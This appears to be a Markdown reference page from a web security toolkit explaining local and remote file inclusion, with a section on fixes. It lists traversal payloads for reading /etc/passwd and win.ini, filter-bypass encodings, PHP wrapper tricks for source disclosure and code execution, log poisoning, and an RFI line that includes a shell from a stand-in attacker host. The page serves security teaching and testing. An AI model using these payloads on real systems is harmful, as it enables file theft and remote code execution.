# File Inclusion (LFI & RFI)

> Tricking an app into including/reading a file path you control — a local file (LFI) or a remote URL (RFI) — leading to source/secret disclosure and often remote code execution.

## What it is
When an application builds a file path from user input (`?page=about`, `?lang=en`) and hands it to an include/read function, an attacker can redirect it: read `/etc/passwd` and source code (LFI), or pull in a remote script (RFI). It is the "read/execute a file" sibling of [path traversal](path-traversal.md).

## How it works
- **LFI**: `include("pages/" . $_GET['page'] . ".php")` → `page=../../../../etc/passwd%00` reads the password file. PHP wrappers turn LFI into source disclosure (`php://filter/convert.base64-encode/resource=index.php`) or RCE (`data://`, `expect://`, `php://input`, log poisoning, `/proc/self/environ`, session files).
- **RFI**: when `allow_url_include` is on, `page=http://attacker/shell.txt` runs attacker PHP directly → instant RCE. Rarer today but devastating.

## How an attacker thinks
"Any parameter that names a page, template, language, theme, report or file is a file read. If I can reach `/etc/passwd`, I can reach config, source, and logs. If I can write to a log/upload and then include it, I have code execution." They chain traversal + wrappers + encoding to defeat filters that only strip one `../` or require a `.php` suffix (bypass with `%00`, path truncation, or `....//`).

## How to prove it (every variant)
- Deep traversal to `/etc/passwd` (Linux) and `windows\win.ini` (Windows).
- Filter bypass: `....//`, URL-encode `%2e%2e%2f`, double-encode `%252e`, null byte `%00`, nested.
- Source disclosure: `php://filter/convert.base64-encode/resource=<file>` → base64 blob.
- RCE chains: log poisoning (inject payload into User-Agent → include the log), `/proc/self/environ`, PHP session files, uploaded file include, `data://`/`expect://` wrappers.
- RFI: host a benign file and include it via `http://` / `\\UNC`.

## How to fix it (blue team)
Never pass user input to file/include APIs. Map inputs to a fixed allow-list of known files (`{'about':'about.php'}`). If a path is unavoidable, canonicalize and confirm it stays within a base directory. Disable `allow_url_include`/`allow_url_fopen`. Least-privilege the app's file access.

## Test it in this toolkit
Active: **LFI/RFI Prober** (`caido/workflows/active/lfi-rfi-prober.js`) and **Path Traversal Prober**. Payloads: `payloads/lfi-traversal/`.

## References
- OWASP: [Path Traversal Prevention](https://cheatsheetseries.owasp.org/cheatsheets/Path_Traversal_Prevention_Cheat_Sheet.html) · [File Upload](file-upload-vulnerabilities.md)
- AppSecExplained: [File Inclusion](https://appsecexplained.gitbook.io/appsecexplained/common-vulns/file-inclusion)
- PortSwigger: [File path traversal](https://portswigger.net/web-security/file-path-traversal)
